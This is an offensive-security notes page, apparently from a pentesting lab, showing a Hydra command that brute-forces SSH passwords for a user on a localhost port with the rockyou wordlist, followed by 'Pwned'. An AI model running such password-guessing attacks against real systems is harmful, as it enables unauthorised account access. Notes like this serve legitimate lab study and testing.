---
description: >-
  Offensive security notes for Brute Force - SSH with Hydra, with practical
  commands, exploitation workflow, validation steps, and pentesting context.
icon: terminal
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Brute Force - SSH with Hydra

1. Launch a brute force attack with **Hydra**:

```bash
hydra -l jordan -P /path/to/wordlists/rockyou.txt ssh://127.0.0.1 -s 2222 -t 15
```

3. Pwned : )

<figure><img src="../../.gitbook/assets/Pasted image 20230809191938.png" alt=""><figcaption></figcaption></figure>
